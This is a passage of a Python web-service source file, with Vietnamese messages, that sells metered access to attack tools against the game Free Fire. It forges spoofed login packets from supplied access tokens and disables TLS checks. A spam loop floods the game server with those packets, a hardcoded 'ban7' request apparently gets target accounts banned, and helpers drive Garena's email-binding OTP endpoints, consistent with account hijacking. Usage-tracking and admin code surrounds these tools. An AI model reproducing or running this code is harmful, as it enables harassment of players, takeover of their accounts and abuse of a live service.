        if response.status not in [200, 201]:
            raise Exception(f"MajorLogin thất bại HTTP {response.status}")
    finally:
        conn.close()
    res = MajoRLoGinrEs_pb2.MajorLoginRes()
    res.ParseFromString(raw_data)
    if not res.token or not res.url:
        raise Exception("Account bị BAN hoặc response thiếu token/url")
    return res.token, res.key, res.iv, res.timestamp, res.url, payload_bytes

def spam_get_login_data(server_url: str, payload_bytes: bytes, jwt_token: str) -> tuple:
    import PorTs_pb2
    url = f"{server_url}/GetLoginData"
    headers = dict(SPAM_HEADERS_LOGINDATA)
    headers["Authorization"] = f"Bearer {jwt_token}"
    try:
        host = server_url.split("//")[-1].split("/")[0]
        headers["Host"] = host
    except: pass

    ssl_ctx = ssl.create_default_context()
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE

    async def _fetch():
        async with aiohttp.ClientSession() as session:
            async with session.post(url, data=payload_bytes, headers=headers, ssl=ssl_ctx, timeout=aiohttp.ClientTimeout(total=15)) as resp:
                if resp.status != 200:
                    raise Exception(f"GetLoginData thất bại HTTP {resp.status}")
                return await resp.read()
    data = asyncio.run(_fetch())
    proto = PorTs_pb2.GetLoginData()
    proto.ParseFromString(data)
    online_addr = proto.Online_IP_Port
    if not online_addr or ":" not in online_addr:
        raise Exception("Không tìm thấy địa chỉ game server trong response")
    online_ip, online_port = online_addr.rsplit(":", 1)
    whisper_addr = proto.AccountIP_Port if proto.AccountIP_Port else None
    whisper_ip = whisper_port = None
    if whisper_addr and ":" in whisper_addr:
        whisper_ip, whisper_port = whisper_addr.rsplit(":", 1)
    return online_ip, online_port, whisper_ip, whisper_port

def spam_build_login_packet(jwt_token: str, key, iv, ts) -> bytes:
    jwt_payload = spam_decode_jwt(jwt_token)
    try:
        acc_id = int(jwt_payload.get('account_id', 0))
    except:
        acc_id = 0
    if isinstance(key, str): key = bytes.fromhex(key) if len(key) == 32 else key.encode()
    if isinstance(iv, str):  iv  = bytes.fromhex(iv)  if len(iv)  == 32 else iv.encode()
    enc_token = spam_aes_encrypt(jwt_token.encode(), key, iv)
    body_len  = len(enc_token)
    exp = int(jwt_payload.get('exp', 0))
    exp_adj = max(exp - 28800, 0)
    acc_hex = acc_id.to_bytes(8, "big").hex()
    time_hex = exp_adj.to_bytes(4, "big").hex()
    body_len_hex = body_len.to_bytes(4, "big").hex()
    header_hex = "0115" + acc_hex + time_hex + body_len_hex
    return bytes.fromhex(header_hex) + enc_token

def spam_send_packet_tcp(ip, port, packet, timeout=5):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            s.connect((ip, int(port)))
            s.sendall(packet)
            try:
                data = s.recv(4096)
                return True, data
            except socket.timeout:
                return True, None
    except Exception as e:
        return False, str(e)

def spam_loop(username, ip, port, packet, interval_ms, end_time, stop_event=None):
    while time.time() < end_time:
        if stop_event and stop_event.is_set():
            break
        if username not in active_spams:
            break
        try:
            success, _ = spam_send_packet_tcp(ip, port, packet, timeout=5)
            if success:
                active_spams[username]['ok'] = active_spams[username].get('ok', 0) + 1
            else:
                active_spams[username]['fail'] = active_spams[username].get('fail', 0) + 1
            active_spams[username]['sent'] = active_spams[username].get('sent', 0) + 1
        except:
            active_spams[username]['fail'] = active_spams[username].get('fail', 0) + 1
        time.sleep(interval_ms / 1000.0)

    if username in active_spams:
        active_spams[username]['status'] = 'finished'
        save_spam_cache(active_spams)

def load_spam_cache():
    if os.path.exists(SPAM_CACHE_FILE):
        try:
            with open(SPAM_CACHE_FILE, 'r', encoding='utf-8') as f:
                return json.load(f)
        except:
            return {}
    return {}

def save_spam_cache(data):
    try:
        clean_data = {}
        for k, v in data.items():
            clean_data[str(k)] = {
                'at': v.get('at'),
                'status': v.get('status'),
                'sent': v.get('sent', 0),
                'ok': v.get('ok', 0),
                'fail': v.get('fail', 0),
                'ip': v.get('ip'),
                'port': v.get('port'),
                'end_time': v.get('end_time'),
                'packet': v.get('packet').hex() if isinstance(v.get('packet'), bytes) else v.get('packet'),
                'interval': v.get('interval'),
                'total_ms': v.get('total_ms')
            }
        with open(SPAM_CACHE_FILE, 'w', encoding='utf-8') as f:
            json.dump(clean_data, f, ensure_ascii=False, indent=2)
    except:
        pass

active_spams = {}

BAN7_BODY_BASE64 = (
    'vGkQhkkYHjne06dPbmJgb36BQ1NdLgk8J+uc+z4/9t4OZ19iWMyn5cH/Pe/DgGHrwHxJ+dRKGho2LCErl+rBWEf/6aWcFflRXiEsvPiGKM3809a+vci8mAQBREdizRWQ6bdeLnlztsqBvlB5OU8WFlmGxsU8UY1U3Zp/eLNTbq0DHqjOxziR+ylXgLlonsckeKvaxa4YE540eXi+9v4ilJunUubievpqUip6XDAyKV7o1spVxiaP0z4d8MLosbeYthPAnK5ykeE8IpnYaru0oDN8o90r820h04frRPJBszlDiarwdjgXaiyeQqAiOgEN63gUoVq2rd0JfYGaHN2f2kJxxO9uCYxyJ6IhCzQq8yAJT2asKa9u7gWB1bB/fJxq4nVxY8am8DI+rqIDvVSF3EdQBDh9qipPFCd0gZx7kDVg/9vM79YAE+FnDgGY3D/niKWsu66SL9+bRcghZxcCMOzKwvRe7hCRU2pDjBw0MRvPnCCa9KpEuO4CgWz+++SP9whlI0dWCi9/snDCN6i9V2TYrSWfbg1i2TRipquGUoi/cP1xPBeMwQlzlf4APMQzvT8MOQotqry+y1+koTpwRKlWgu7QLmiumn4dwd9HARVMThSH46kwlD8xep4sLVf6/BbjWixBMVRKFi1w9zpVVe+w6rBYhtBHXfjqjg2sCzF1mlBabMbW4L2yXEmABaQG/l0jmaGEWh6kzMY9T1nzV1Wcw5lF7X+pwQEnAn6i5coowNGKrTGUJ2wa3+tAxGcm9zozCvj8yd2pOXmta46GoREDQk+U99uHHvjqzsSNeBq8ffL5zibtv0pZPhnUuSP76YkhCcdtDilaecBElnt9eFfo8cy2B3Z0wbhG20nKNfYuhgZMZuSPRjmQphlfyl1hpoSG5xMQ7bdqZAkoTkZlFpCL4y02yUlImI7Z8jnA3i4un3UOq1rXrMza+bqNsMhrJ/aUS3mnoXr23yzuUc56zyYQtzJx6VCupsHraP7brcDbBS76Gp2o0oT2iE4Y55ZyAEgdt307DzJknHEHdGuoOG4Yzy5bI7HnukmnUjoiIdJEr7iJdOLppdB+ZDXPkHps5ysskdapRp0i2x1gMpW9XU1LY1cNAsTmAvHcz2GZA2OjtvS0roiay2rkUqNgmN8cPygK3j6ycfpkHc1PkUnmG1CNjMy3qP7c18qvDdSYfiq99Wra4l5L2dV3dE/kGpc1fgwWo94UPIes67wg/TrRR85GxPcpIX3IUOGMyEX1VWJTS2PvTm3S4xrerobDKG5V'
)
BAN7_API_URL = 'https://clientbp.ggpolarbear.com/GetLoginData'

class FreeFireLogin:
    def __init__(self):
        self.botid = None
        self.nickname = None
        self.region = None
        self.token = None
        self.ChatIP = None
        self.OnlineIP = None
        self.OnlinePort = None
        self.ChatPort = None
        self.key = None
        self.iv = None
        self.base_url = None
        self.packetAuth = None
        self.AuthenCode = None
        self.GuildIds = None
        self.running = False
        self.sock39699 = None
        self.sock39801 = None
        self._gen = None
        self._bot = None
        self.token_valid = False
        
    def check_token_api(self, access_token):
        try:
            url = f"https://100067.connect.garena.com/oauth/token/inspect?token={access_token}"
            response = requests.get(url, timeout=10)
            if response.status_code == 200:
                data = response.json()
                if "error" not in data:
                    return True, "Token hợp lệ", data
                else:
                    return False, f"Token không hợp lệ: {data.get('error')}", None
            else:
                return False, f"Lỗi API: {response.status_code}", None
        except Exception as e:
            return False, f"Lỗi kiểm tra: {str(e)}", None
    
    def login(self, access_token):
        try:
            valid, msg, info = self.check_token_api(access_token)
            if not valid:
                return {"status": False, "message": msg}

            data = info
            if not data:
                return {"status": False, "message": "Account not found"}
            
            self.botid = int(data["UserAccountUID"])
            self.token = data["UserAuthToken"]
            self.region = str(data["LockRegion"])
            self.base_url = data["BaseUrl"]
            self.key = bytes(data["key"])
            self.iv = bytes(data["iv"])
            self.packetAuth = bytes(data["UserAuthPacket"])
            
            try:
                self.nickname = data.get("logindata", {}).get("4")
                if not self.nickname:
                    raise Exception("Empty nickname")
            except:
                try:
                    raw = data.get("UserNickName", "")
                    self.nickname = base64.b64decode(raw).decode("utf-8", errors="ignore")
                except:
                    self.nickname = "Unknown"
            
            if data.get("GuildData"):
                self.AuthenCode = data.get("GuildData").get("secret_code")
                self.GuildIds = data.get("GuildData").get("id")
            
            self._gen = TAO_PACKET(data["logindata"], data)
            self._bot = self.bot_session(self)
            self.token_valid = True
            
            return {
                "status": True,
                "data": {
                    "uid": self.botid,
                    "nickname": self.nickname,
                    "region": self.region,
                    "guild_id": self.GuildIds,
                    "chat_ip": self.ChatIP,
                    "chat_port": self.ChatPort,
                    "online_ip": self.OnlineIP,
                    "online_port": self.OnlinePort,
                    "base_url": self.base_url
                }
            }
        except Exception as e:
            return {"status": False, "message": str(e)}
    
    def connect_online(self):
        if not self.OnlineIP or not self.OnlinePort:
            return False
        try:
            self.sock39699 = socket.create_connection(
                (self.OnlineIP, int(self.OnlinePort))
            )
            self.sock39699.sendall(self.packetAuth)
            self.running = True
            return True
        except Exception as e:
            return False
    
    def connect_chat(self):
        if not self.ChatIP or not self.ChatPort:
            return False
        try:
            self.sock39801 = socket.create_connection(
                (self.ChatIP, int(self.ChatPort))
            )
            self.sock39801.sendall(self.packetAuth)
            if self.GuildIds and self.AuthenCode:
                self.sock39801.send(self._bot.join_channel(self.GuildIds, self.AuthenCode, 1))
            self.sock39801.send(self._bot.join_channel(None, None, 5))
            return True
        except Exception as e:
            return False
    
    def disconnect(self):
        self.running = False
        self.token_valid = False
        for sock in [self.sock39699, self.sock39801]:
            try:
                if sock:
                    sock.shutdown(2)
                    sock.close()
            except:
                pass
        self.sock39699 = None
        self.sock39801 = None
    
    class bot_session:
        def __init__(self, parent):
            self.par = parent
        def __getattr__(self, name):
            return getattr(self.par._gen, name)
        def reply(self, Id, Tp, Ms):
            try:
                if self.par.running and self.par.sock39801:
                    self.par.sock39801.sendall(
                        self.par._gen.send_message(Ms, Tp, Id)
                    )
            except:
                pass

def firebase_get(path):
    global FIREBASE_LAST_OK
    path = path.strip('/')
    url = f"{FIREBASE_URL}/{path}.json?auth={FIREBASE_SECRET}"
    for attempt in range(3):
        try:
            response = requests.get(url, timeout=FIREBASE_TIMEOUT)
            if response.status_code == 200:
                FIREBASE_LAST_OK = True
                return response.json()
            print(f"Firebase GET {path} failed with HTTP {response.status_code}")
        except requests.RequestException as error:
            if attempt == 2:
                print(f"Firebase GET {path} failed: {error}")
        if attempt < 2:
            time.sleep(0.2 * (attempt + 1))
    FIREBASE_LAST_OK = False
    return None

def firebase_set(path, data):
    try:
        path = path.strip('/')
        url = f"{FIREBASE_URL}/{path}.json?auth={FIREBASE_SECRET}"
        response = requests.put(url, json=data, timeout=FIREBASE_TIMEOUT)
        if response.status_code != 200:
            print(f"Firebase PUT {path} failed with HTTP {response.status_code}: {response.text[:200]}")
        return response.status_code == 200
    except requests.RequestException as error:
        print(f"Firebase PUT {path} failed: {error}")
        return False

def firebase_update(path, data):
    try:
        path = path.strip('/')
        url = f"{FIREBASE_URL}/{path}.json?auth={FIREBASE_SECRET}"
        response = requests.patch(url, json=data, timeout=FIREBASE_TIMEOUT)
        if response.status_code != 200:
            print(f"Firebase PATCH {path} failed with HTTP {response.status_code}")
        return response.status_code == 200
    except requests.RequestException as error:
        print(f"Firebase PATCH {path} failed: {error}")
        return False

def load_local_store():
    default_store = {'users': {}, 'keys': {}, 'pro': {}, 'usage': {}, 'visits': {}, 'features': {}, 'temp_tokens': {},
                     'api_error_history': [], 'suspicious_ips': [], 'login_history': []}
    try:
        with LOCAL_USERS_LOCK:
            if os.path.exists(LOCAL_DATA_FILE):
                with open(LOCAL_DATA_FILE, 'r', encoding='utf-8') as file:
                    data = json.load(file)
                if isinstance(data, dict):
                    return {**default_store, **data}
            for name, key in ((LOCAL_USERS_FILE, 'users'), (LOCAL_KEYS_FILE, 'keys'), (LOCAL_PRO_FILE, 'pro')):
                if os.path.exists(name):
                    with open(name, 'r', encoding='utf-8') as file:
                        data = json.load(file)
                    if isinstance(data, dict):
                        default_store[key] = data
            save_local_store(default_store)
            return default_store
    except (OSError, ValueError) as error:
        print(f"Local data read failed: {error}")
        return default_store

def save_local_store(data):
    try:
        with open(LOCAL_DATA_FILE, 'w', encoding='utf-8') as file:
            json.dump(data, file, ensure_ascii=False, indent=2)
        return True
    except OSError as error:
        print(f"Local data write failed: {error}")
        return False

def admin_is_authenticated():
    return bool(session.get('admin_authenticated') or session.get('admin_logged_in'))

def current_admin_role():
    if session.get('admin_role'):
        return session['admin_role']
    if session.get('admin_username') == ADMIN_USERNAME:
        return 'super_admin'
    return 'viewer'

def admin_password_hash():
    return load_local_store().get('settings', {}).get('admin_password_hash', ADMIN_PASSWORD_HASH)

def maintenance_enabled():
    return bool(load_local_store().get('settings', {}).get('maintenance'))

def key_is_expired(key):
    if key.get('is_lifetime') or not key.get('expiry'):
        return False
    try:
        return datetime.strptime(key['expiry'], '%Y-%m-%d %H:%M:%S') <= datetime.now()
    except (TypeError, ValueError):
        return False

def sanitize_web_input(value, field_name=''):
    sensitive_fields = ('password', 'token', 'secret', 'authorization', 'cookie', 'api_key', 'access_key', 'key_code')
    if any(word in field_name.lower() for word in sensitive_fields):
        return '[redacted]'
    if isinstance(value, dict):
        return {str(key): sanitize_web_input(item, str(key)) for key, item in value.items()}
    if isinstance(value, list):
        return [sanitize_web_input(item, field_name) for item in value[:20]]
    if isinstance(value, str):
        return value[:500]
    return value

def record_web_input():
    if request.path.startswith('/static/') or request.path in ('/favicon.ico', '/styles.css', '/script.js'):
        return

    input_data = {}
    if request.args:
        input_data['GET'] = sanitize_web_input(request.args.to_dict(), 'query')
    if request.form:
        input_data['FORM'] = sanitize_web_input(request.form.to_dict(), 'form')
    if request.is_json:
        input_data['JSON'] = sanitize_web_input(request.get_json(silent=True) or {}, 'json')
    if not input_data:
        return

    event = {
        'timestamp': datetime.now().isoformat(),
        'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
        'username': session.get('username') or session.get('admin_username'),
        'method': request.method,
        'path': request.path,
        'input': input_data
    }
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        events = data.setdefault('audit_events', [])
        events.append(event)
        data['audit_events'] = events[-1000:]
        save_local_store(data)

def record_api_error(response):
    event = {
        'request_id': getattr(request, 'request_id', ''),
        'timestamp': datetime.now().isoformat(),
        'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
        'username': session.get('username') or session.get('admin_username'),
        'method': request.method,
        'path': request.path,
        'status_code': response.status_code,
        'duration_ms': round((time.perf_counter() - request._started_at) * 1000, 2)
    }
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        errors = data.setdefault('api_error_history', [])
        errors.append(event)
        data['api_error_history'] = errors[-API_ERROR_HISTORY_LIMIT:]
        save_local_store(data)

def record_suspicious_ip(status_code, reason='request_rejected'):
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        events = data.setdefault('suspicious_ips', [])
        events.append({'ip': ip, 'status_code': status_code, 'reason': reason,
                       'path': request.path, 'at': datetime.now().isoformat()})
        data['suspicious_ips'] = events[-1000:]
        save_local_store(data)

def record_login_event(username, success, reason=''):
    event = {'username': username or '[unknown]',
             'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
             'at': datetime.now().isoformat(), 'success': success, 'reason': reason}
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        events = data.setdefault('login_history', [])
        events.append(event)
        data['login_history'] = events[-1000:]
        if not success:
            suspicious = data.setdefault('suspicious_ips', [])
            suspicious.append({'ip': event['ip'], 'status_code': 401,
                               'reason': 'failed_login', 'path': request.path,
                               'at': event['at']})
            data['suspicious_ips'] = suspicious[-1000:]
        save_local_store(data)

def record_admin_action(action, details=None):
    event = {
        'timestamp': datetime.now().isoformat(),
        'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
        'username': session.get('admin_username', 'admin'),
        'method': request.method,
        'path': request.path,
        'action': action,
        'details': sanitize_web_input(details or {})
    }
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        events = data.setdefault('audit_events', [])
        events.append(event)
        data['audit_events'] = events[-1000:]
        save_local_store(data)

def load_local_users():
    return load_local_store().get('users', {})

def save_local_user(username, user_data):
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        data.setdefault('users', {})[username] = user_data
        return save_local_store(data)

def load_local_keys():
    return load_local_store().get('keys', {})

def save_local_key(key_code, key_data):
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        data.setdefault('keys', {})[key_code] = key_data
        return save_local_store(data)

def load_local_pro():
    return load_local_store().get('pro', {})

def save_local_pro(username, tool_name, activation_data):
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        data.setdefault('pro', {}).setdefault(username, {})[tool_name] = activation_data
        return save_local_store(data)

def track_visit():
    try:
        visits = firebase_get('visits')
        if not visits:
            visits = load_local_store().get('visits', {})
        today = datetime.now().strftime('%Y-%m-%d')
        visits[today] = visits.get(today, 0) + 1
        if not firebase_set('visits', visits):
            with LOCAL_USERS_LOCK:
                data = load_local_store()
                data['visits'] = visits
                save_local_store(data)
    except Exception as e:
        print(f"Error tracking visit: {e}")

def track_visit_async():
    threading.Thread(target=track_visit, daemon=True).start()

def load_users():
    try:
        users = firebase_get('users')
        return users if users else load_local_users()
    except:
        return {}

def save_users(users):
    if not firebase_set('users', users):
        with LOCAL_USERS_LOCK:
            data = load_local_store()
            data['users'] = users
            save_local_store(data)

def load_usage():
    try:
        usage = firebase_get('usage')
        return usage if usage else load_local_store().get('usage', {})
    except:
        return {}

def save_usage(usage):
    if not firebase_set('usage', usage):
        with LOCAL_USERS_LOCK:
            data = load_local_store()
            data['usage'] = usage
            save_local_store(data)

def get_user_usage(username):
    usage = load_usage()
    users = load_users()
    user_data = users.get(username, {})
    user_usage = usage.get(username, {'ban7': 0, 'spam_log': 0, 'is_pro': False})
    user_usage['is_pro'] = user_data.get('is_pro', False) or user_usage.get('is_pro', False)
    return user_usage

def daily_usage_count(username, feature):
    usage = load_usage().get(username, {})
    today = datetime.now().strftime('%Y-%m-%d')
    return usage.get('daily', {}).get(today, {}).get(feature, 0)

def check_daily_limit(username, feature):
    if check_tool_pro(username, 'all'):
        return None
    used = daily_usage_count(username, feature)
    if used >= DAILY_USAGE_LIMIT:
        return f'Bạn đã đạt giới hạn {DAILY_USAGE_LIMIT} lượt/ngày cho tính năng này.'
    return None

def update_user_usage(username, feature):
    usage = load_usage()
    if username not in usage:
        usage[username] = {'ban7': 0, 'spam_log': 0, 'is_pro': False}
    usage[username][feature] = usage[username].get(feature, 0) + 1
    today = datetime.now().strftime('%Y-%m-%d')
    usage[username].setdefault('daily', {}).setdefault(today, {})[feature] = daily_usage_count(username, feature) + 1
    save_usage(usage)
    return usage[username]

def decode_nickname(encoded: str) -> str:
    try:
        raw = base64.b64decode(encoded)
        dec = bytearray()
        for i, b in enumerate(raw): dec.append(b ^ SECRET_KEY[i % len(SECRET_KEY)])
        return dec.decode("utf-8", errors="replace")
    except Exception: return encoded

def aes_encrypt(data: bytes, key=AES_KEY, iv=AES_IV) -> bytes:
    if isinstance(key, str): key = bytes.fromhex(key) if len(key) == 32 else key.encode()
    if isinstance(iv, str):  iv  = bytes.fromhex(iv)  if len(iv)  == 32 else iv.encode()
    if isinstance(key, list) and len(key) > 0: key = key[0]
    if isinstance(iv, list) and len(iv) > 0: iv = iv[0]
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return cipher.encrypt(pad(data, AES.block_size))

def aes_decrypt(data: bytes, key=AES_KEY, iv=AES_IV) -> bytes:
    if isinstance(key, str): key = bytes.fromhex(key) if len(key) == 32 else key.encode()
    if isinstance(iv, str):  iv  = bytes.fromhex(iv)  if len(iv)  == 32 else iv.encode()
    if isinstance(key, list) and len(key) > 0: key = key[0]
    if isinstance(iv, list) and len(iv) > 0: iv = iv[0]
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return unpad(cipher.decrypt(data), AES.block_size)

def parse_proto(data: bytes) -> dict:
    result = {}
    idx = 0
    while idx < len(data):
        try:
            tag = data[idx]; idx += 1
            fn = tag >> 3; wt = tag & 0x07
            if wt == 0:
                val = 0; shift = 0
                while idx < len(data):
                    b = data[idx]; idx += 1
                    val |= (b & 0x7F) << shift
                    if not (b & 0x80): break
                    shift += 7
                if fn in result:
                    if not isinstance(result[fn], list): result[fn] = [result[fn]]
                    result[fn].append(val)
                else: result[fn] = val
            elif wt == 2:
                ln = 0; shift = 0
                while idx < len(data):
                    b = data[idx]; idx += 1
                    ln |= (b & 0x7F) << shift
                    if not (b & 0x80): break
                    shift += 7
                vb = data[idx:idx+ln]; idx += ln
                if fn in result:
                    if not isinstance(result[fn], list): result[fn] = [result[fn]]
                    result[fn].append(vb)
                else: result[fn] = vb
            elif wt == 1:
                idx += 8
            elif wt == 5:
                idx += 4
            else: break
        except: break
    return result

def decode_jwt(token: str) -> dict:
    parts = token.split(".")
    if len(parts) < 2: return {}
    p = parts[1] + "=" * (-len(parts[1]) % 4)
    try:
        payload = json.loads(base64.urlsafe_b64decode(p).decode())
        if "nickname" in payload and isinstance(payload["nickname"], str):
            payload["nickname"] = decode_nickname(payload["nickname"])
        return payload
    except: return {}

def convert_time(seconds):
    d, s = divmod(int(seconds), 86400)
    h, s = divmod(s, 3600)
    m, s = divmod(s, 60)
    return f"{d}d {h}h {m}m {s}s"

GARENA_HEADERS = {
    "User-Agent": "GarenaMSDK/4.0.19P9(Redmi Note 5 ;Android 9;en;US;)",
    "Connection": "Keep-Alive",
    "Accept-Encoding": "gzip"
}

def send_otp(email, access_token):
    url = "https://100067.connect.garena.com/game/account_security/bind:send_otp"
    data = {"email": email, "locale": "en_MA", "region": "IND",
            "app_id": "100067", "access_token": access_token}
    try:
        return requests.post(url, headers=GARENA_HEADERS, data=data)
    except Exception as e:
        return None

def verify_otp(otp, email, access_token):
    url = "https://100067.connect.garena.com/game/account_security/bind:verify_otp"
    data = {"app_id": "100067", "access_token": access_token, "otp": otp, "email": email}
    return requests.post(url, data=data, headers=GARENA_HEADERS)

def cancel_request(access_token):
    url = "https://100067.connect.garena.com/game/account_security/bind:cancel_request"
    payload = {'app_id': "100067", 'access_token': access_token}
    try: requests.post(url, data=payload, headers=GARENA_HEADERS)
    except: pass

def extract_eat_from_input(raw: str) -> str:
    raw = raw.strip()
    if raw.startswith('http'):
        m = re.search(r'[?&]eat=([a-fA-F0-9]+)', raw)
        if m: return m.group(1)
    return raw

def eat_to_access(eat_token: str) -> str:
    TARGET = "https://api-otrss.garena.com/support/callback/"
    session = requests.Session()
    resp = session.get(TARGET, params={'access_token': eat_token}, allow_redirects=False)
    while resp.status_code in (301, 302, 303, 307, 308):
        location = resp.headers.get('Location', '')
        if not location: break
        if not location.startswith(('http://', 'https://')):
            base = urlparse(TARGET)
            location = base._replace(path=location).geturl()
        resp = session.get(location, allow_redirects=False)
    parsed = urlparse(resp.url)
    params = parse_qs(parsed.query)
    return params.get('access_token', [None])[0]

def build_login_payload(open_id: str, access_token: str, platform: int) -> bytes:
    now = str(datetime.now())[:19]
    pl = bytearray()
    pl += _str_field(3,  now)
    pl += _str_field(22, open_id)
    pl += _str_field(23, str(platform))
    pl += _str_field(29, access_token)
    pl += _str_field(99, str(platform))
    return bytes(pl)

def build_login_packet_from_jwt(jwt_token: str, key, iv) -> bytes:
    payload = decode_jwt(jwt_token)
    acc_id = int(payload.get('account_id', 0))
    exp = int(payload.get('exp', 0))
    exp_adj = max(exp - 28800, 0)
    enc_token = aes_encrypt(jwt_token.encode(), key, iv)
    body_len  = len(enc_token)
    acc_hex      = acc_id.to_bytes(8, "big").hex()
    time_hex     = exp_adj.to_bytes(4, "big").hex()
    body_len_hex = body_len.to_bytes(4, "big").hex()
    header_hex = "0115" + acc_hex + time_hex + body_len_hex
    return bytes.fromhex(header_hex) + enc_token

def parse_duration(duration_str: str) -> int:
    total = 0
    parts = duration_str.split(':')
    for part in parts:
        if part.endswith('d'):
            total += int(part[:-1]) * 86400
        elif part.endswith('h'):
            total += int(part[:-1]) * 3600
        elif part.endswith('m'):
            total += int(part[:-1]) * 60
        elif part.endswith('s'):
            total += int(part[:-1])
        else:
            total += int(part)
    return total

def _varint(v):
    r = bytearray()
    while v > 0x7F:
        r.append((v & 0x7F) | 0x80); v >>= 7
    r.append(v); return bytes(r)

def _int_field(f, v):
    return _varint((f << 3) | 0) + _varint(v)

def _str_field(f, v):
    if isinstance(v, str): v = v.encode()
    return _varint((f << 3) | 2) + _varint(len(v)) + v

# ---------------- SimpleProtobuf Class for Ban 7 ---------------- #
class SimpleProtobuf:
    @staticmethod
    def encode_varint(value):
        result = bytearray()
        while value > 0x7F:
            result.append((value & 0x7F) | 0x80)
            value >>= 7
        result.append(value & 0x7F)
        return bytes(result)   

    @staticmethod
    def decode_varint(data, start_index=0):
        value = 0
        shift = 0
        index = start_index
        while index < len(data):
            byte = data[index]
            index += 1
            value |= (byte & 0x7F) << shift
            if not (byte & 0x80):
                break
            shift += 7
        return value, index    

    @staticmethod
    def parse_protobuf(data):
        result = {}
        index = 0        
        while index < len(data):
            if index >= len(data):
                break
            tag = data[index]
            field_num = tag >> 3
            wire_type = tag & 0x07
            index += 1            
            if wire_type == 0:
                value, index = SimpleProtobuf.decode_varint(data, index)
                result[field_num] = value
            elif wire_type == 2:
                length, index = SimpleProtobuf.decode_varint(data, index)
                if index + length <= len(data):
                    value_bytes = data[index:index + length]
                    index += length
                    try:
                        result[field_num] = value_bytes.decode('utf-8')
                    except:
                        result[field_num] = value_bytes
            else:
                break
        
        return result    

    @staticmethod
    def encode_string(field_number, value):
        if isinstance(value, str):
            value = value.encode('utf-8')        
        result = bytearray()
        result.extend(SimpleProtobuf.encode_varint((field_number << 3) | 2))
        result.extend(SimpleProtobuf.encode_varint(len(value)))
        result.extend(value)
        return bytes(result)   

    @staticmethod
    def encode_int32(field_number, value):
        result = bytearray()
        result.extend(SimpleProtobuf.encode_varint((field_number << 3) | 0))
        result.extend(SimpleProtobuf.encode_varint(value))
        return bytes(result)   

    @staticmethod
    def create_login_payload(open_id, access_token, platform):
        p = str(platform)
        random_ip = f"1{random.randint(0,9)}{random.randint(0,9)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        random_device = f"Google|{str(uuid.uuid4())}"

        payload = bytearray()
        payload.extend(SimpleProtobuf.encode_string(3,  datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        payload.extend(SimpleProtobuf.encode_string(4,  "free fire"))
        payload.extend(SimpleProtobuf.encode_int32 (5,  4))
        payload.extend(SimpleProtobuf.encode_string(7,  "1.123.1"))
        payload.extend(SimpleProtobuf.encode_string(8,  "Android OS 11 / API-30 (RP1A.200720.012/G991BXXU3AUL1)"))
        payload.extend(SimpleProtobuf.encode_string(9,  "Handheld"))
        payload.extend(SimpleProtobuf.encode_string(10, "vn"))
        payload.extend(SimpleProtobuf.encode_string(11, "WIFI"))
        payload.extend(SimpleProtobuf.encode_int32 (12, 2400))
        payload.extend(SimpleProtobuf.encode_int32 (13, 1080))
        payload.extend(SimpleProtobuf.encode_string(14, "560"))
        payload.extend(SimpleProtobuf.encode_string(15, "ARM64 FP ASIMD AES | 8192 | 8"))
        payload.extend(SimpleProtobuf.encode_int32 (16, 3328))
        payload.extend(SimpleProtobuf.encode_string(17, "Adreno (TM) 640"))
        payload.extend(SimpleProtobuf.encode_string(18, "OpenGL ES 3.2 V@0490.0 (GIT@f51fd3a, Ia8bab3e8c8, 1602597876) (Date:10/13/20)"))
        payload.extend(SimpleProtobuf.encode_string(19, random_device))
        payload.extend(SimpleProtobuf.encode_string(20, random_ip))
        payload.extend(SimpleProtobuf.encode_string(21, "en"))
        payload.extend(SimpleProtobuf.encode_string(22, open_id))
        payload.extend(SimpleProtobuf.encode_string(23, p))
        payload.extend(SimpleProtobuf.encode_string(24, "Handheld"))
        payload.extend(SimpleProtobuf.encode_string(25, "samsung SM-G991B"))
        payload.extend(SimpleProtobuf.encode_string(29, access_token))
        payload.extend(SimpleProtobuf.encode_int32 (30, 1))
        payload.extend(SimpleProtobuf.encode_string(41, "vn"))
        payload.extend(SimpleProtobuf.encode_string(42, "WIFI"))
        payload.extend(SimpleProtobuf.encode_string(57, "4a10243f7968f0b4bea6b7c7c678e6fa"))
        payload.extend(SimpleProtobuf.encode_int32 (60, 2019120270))
        payload.extend(SimpleProtobuf.encode_int32 (61, 1424))
        payload.extend(SimpleProtobuf.encode_int32 (62, 3349))
        payload.extend(SimpleProtobuf.encode_int32 (63, 24))
        payload.extend(SimpleProtobuf.encode_int32 (64, 1552))
        payload.extend(SimpleProtobuf.encode_int32 (65, 2019120270))
        payload.extend(SimpleProtobuf.encode_int32 (66, 1552))
        payload.extend(SimpleProtobuf.encode_int32 (67, 2019120270))
        payload.extend(SimpleProtobuf.encode_int32 (73, 1))
        payload.extend(SimpleProtobuf.encode_string(74, "/data/app/~~lqYdjEs9bd43CagTaQ9JPg==/com.dts.freefireth-i72Sh_-sI0zZHs5Bw6aufg==/lib/arm64"))
        payload.extend(SimpleProtobuf.encode_int32 (76, 2))
        payload.extend(SimpleProtobuf.encode_string(77, "4a10243f7968f0b4bea6b7c7c678e6fa|/data/app/~~lqYdjEs9bd43CagTaQ9JPg==/com.dts.freefireth-i72Sh_-sI0zZHs5Bw6aufg==/base.apk"))
        payload.extend(SimpleProtobuf.encode_int32 (78, 2))
        payload.extend(SimpleProtobuf.encode_int32 (79, 2))
        payload.extend(SimpleProtobuf.encode_string(81, "64"))
